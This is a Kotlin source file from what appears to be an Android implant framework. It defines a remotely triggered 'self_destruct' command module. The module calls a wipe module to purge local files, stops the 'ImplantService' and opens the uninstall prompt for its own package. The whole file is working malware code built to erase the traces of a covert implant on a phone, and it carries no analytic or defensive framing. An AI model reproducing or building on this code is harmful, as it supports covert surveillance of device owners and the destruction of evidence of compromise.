package com.platform.agent.modules

import android.content.Context
import android.content.Intent
import android.net.Uri
import com.platform.agent.core.Logx
import com.platform.agent.core.Threading
import com.platform.agent.service.ImplantService
import org.json.JSONObject
import java.util.concurrent.TimeUnit

object SelfDestructModule : ImplantModule {
    override val commandName = "self_destruct"
    override val sensitive = true

    override fun execute(context: Context, params: JSONObject): JSONObject {
        val purgeLocal = params.optBoolean("purge_local", true)
        val launchUninstallUi = params.optBoolean("uninstall_ui", true)

        if (purgeLocal) {
            WipeModule.execute(context, JSONObject().put("include_files", true))
        }

        Threading.backgroundPool.schedule({
            try {
                ImplantService.instance?.stopSelf()
                if (launchUninstallUi) {
                    val intent = Intent(
                        Intent.ACTION_DELETE,
                        Uri.parse("package:${context.packageName}")
                    ).apply {
                        addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
                    }
                    context.startActivity(intent)
                }
            } catch (ex: Exception) {
                Logx.w("SelfDestructModule", "Teardown step error", ex)
            }
        }, 500L, TimeUnit.MILLISECONDS)

        return JSONObject()
            .put("ok", true)
            .put("package_name", context.packageName)
            .put("purge_local", purgeLocal)
    }
}
